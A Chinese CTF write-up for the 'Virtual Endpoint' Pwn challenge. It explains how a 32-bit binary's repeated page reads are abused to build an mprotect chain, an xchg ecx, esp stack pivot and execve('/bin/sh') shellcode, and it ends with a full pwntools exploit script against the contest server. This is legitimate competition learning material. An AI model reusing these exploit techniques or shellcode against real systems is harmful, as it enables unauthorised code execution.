---
title: "虚拟终点｜极客大挑战 WP"
date: "2026-12-12T00:00:00+08:00"
draft: false
summary: "第十七届极客大挑战 Pwn / Week2，虚拟终点 解题记录。"
description: "第十七届极客大挑战 · Pwn / Week2"
author: "Shamirsol / Stimecho"
categories: ["日常学习"]
tags: ["CTF", "Pwn", "极客大挑战"]
competition: "geek-17"
competition_order: 10
challenge: "虚拟终点"
discipline: "Pwn"
week: "Week2"
ShowToc: true
ShowPostNavLinks: true
---

查保护和架构：

![虚拟终点 解题截图 1](776dec5ea5a6aae3b8350f5bbd316343.png)

看伪代码：

![虚拟终点 解题截图 2](305396f3ed738bee100e8aebcb43a3b2.png)

读完必要的伪代码，总结：

程序是 32 位、非 PIE。它 mmap 一大块内存当工作区，然后提供几个操作：

1.往工作区读入一页(0x1000 字节)

2.切换 / 触发

关键机制：每读一次，都会往同一页的开头写入一个"指向下一次读"的地址。反复读上千次，就能把一块精心构造的布局一层层"叠"到目标位置。得先用mprotect把它改成可执行，再跳进 shellcode

而每次读入的 0x1000 字节里，可以这样安排：

- 偏移 0x20：放下一轮要跳的地址，让循环继续；
- 偏移 0x300：放一串 mprotect(target, 0x1000, 7) 的调用参数——把含 shellcode 的页改成可读可写可执行；
- 偏移 0xb00：放一个 xchg ecx, esp; ret gadget，用来做**栈迁移**；
- 偏移 0x400：放 shellcode(32 位 execve("/bin/sh"))。

mprotect 返回后本来会 ret 到一个地址，我把那个位置也安排好，让它接着走栈迁移。

而在最后一页的栈里，偏移 0xd0c 放着我想让 esp 落到的地址。xchg ecx, esp; ret 这条 gadget 把 ecx(我预设好的指针)和 esp 交换，于是栈"跳"到我构造的位置，随后的 ret 就顺着新栈走到 shellcode

整条输入流有两千多轮 × 每轮 0x1000 字节，非常长。一次性 send 会撑爆管道。所以 exp 按 0x8000 字节一块分开发，你问我怎么知道的？不这么干exp根本行不通

exp:

```python
from pwn import *
context(arch = 'i386' , os = 'Linux')
e = ELF('./pwn')
io = remote('nc1.ctfplus.cn',11283)

mprotect_plt = e.plt['mprotect']
xchg_ecx_esp_ret = next(e.search(asm('xchg ecx, esp; ret')[:3]))

# 程序把页面映射到固定基址,反复读 0x1000 写同一个页,靠轮数把布局"叠"出来
base = 1 << 28

target = base + 0x900000   #80497f4: add  eax, 0x900000
rounds = 0x901
q2 = target + 0x300     #这些数字同理都来自main反汇编
shell = target + 0x400
p = target + 0x40

sc = asm('''
xor eax, eax
push eax
push 0x68732f2f
push 0x6e69622f
mov ebx, esp
push eax
push ebx
mov ecx, esp
xor edx, edx
mov al, 0xb
int 0x80
''')

# 每次读入的一页:偏移 0x20 指向下一轮,0x300 放 mprotect 调用链,0xb00 放栈切换,0x400 放 shellcode
layout = bytearray(0x1000)
layout[0x20:0x24] = p32(q2)
layout[0x300:0x304] = p32(mprotect_plt)
layout[0x304:0x308] = p32(shell)
layout[0x308:0x30c] = p32(target)
layout[0x30c:0x310] = p32(0x1000)
layout[0x310:0x314] = p32(7)
layout[0xb00:0xb04] = p32(xchg_ecx_esp_ret)
layout[0x400:0x400 + len(sc)] = sc

# 最后一页的栈:0xd0c 处是栈切换后要落的地址
stk = bytearray(0x1000)
stk[0xd0c:0xd10] = p32(p)

one = b'1\n' + bytes(layout)
stream = b'1\n' + one * rounds + b'2\n' + bytes(stk) + b'3\n'

# 数据流很大,分块发送不然exp逻辑上没问题但就是不能得到shell
for i in range(0, len(stream), 0x8000):
    io.send(stream[i:i + 0x8000])
    io.recvrepeat(0.02)

io.interactive()

```
